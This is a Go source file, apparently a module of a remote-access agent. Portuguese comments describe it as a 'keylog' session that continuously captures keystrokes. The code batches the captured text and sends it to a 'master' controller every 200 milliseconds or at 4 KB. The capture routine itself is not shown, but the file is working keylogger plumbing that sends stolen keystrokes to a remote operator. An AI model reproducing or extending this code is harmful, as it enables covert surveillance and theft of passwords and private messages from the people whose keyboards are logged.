// language: Go, file: agent/internal/keylog/keylog.go
// Sessão `keylog`: captura contínua de teclas e envio de texto UTF-8 ao master.
// O texto é agregado em blocos para não pagar um frame E2E por tecla.
package keylog

import (
	"strings"
	"sync"
	"time"
)

type capture interface {
	Start(emit func(string)) error
	Close()
	Done() <-chan struct{}
}

type Handler struct {
	send func([]byte) error
	ch   chan string
	stop chan struct{}
	done chan struct{}
	once sync.Once
	cap  capture
}

func New(layout string) *Handler {
	return &Handler{
		ch:   make(chan string, 512),
		stop: make(chan struct{}),
		done: make(chan struct{}),
		cap:  newCapture(layout),
	}
}

func (h *Handler) Start(send func([]byte) error) error {
	h.send = send
	if err := h.cap.Start(h.emit); err != nil {
		close(h.done)
		return err
	}
	go h.run()
	return nil
}

func (h *Handler) emit(s string) {
	if s == "" {
		return
	}
	select {
	case h.ch <- s:
	case <-h.stop:
	}
}

func (h *Handler) run() {
	defer close(h.done)
	var b strings.Builder
	flush := func() bool {
		if b.Len() == 0 {
			return true
		}
		if err := h.send([]byte(b.String())); err != nil {
			return false
		}
		b.Reset()
		return true
	}
	t := time.NewTicker(200 * time.Millisecond)
	defer t.Stop()
	for {
		select {
		case s := <-h.ch:
			b.WriteString(s)
			if b.Len() >= 4096 && !flush() {
				h.Close()
				return
			}
		case <-t.C:
			if !flush() {
				h.Close()
				return
			}
		case <-h.cap.Done():
			flush()
			h.Close()
			return
		case <-h.stop:
			flush()
			return
		}
	}
}

func (h *Handler) OnData([]byte) {}

func (h *Handler) Close() {
	h.once.Do(func() {
		close(h.stop)
		h.cap.Close()
	})
}

func (h *Handler) Done() <-chan struct{} { return h.done }
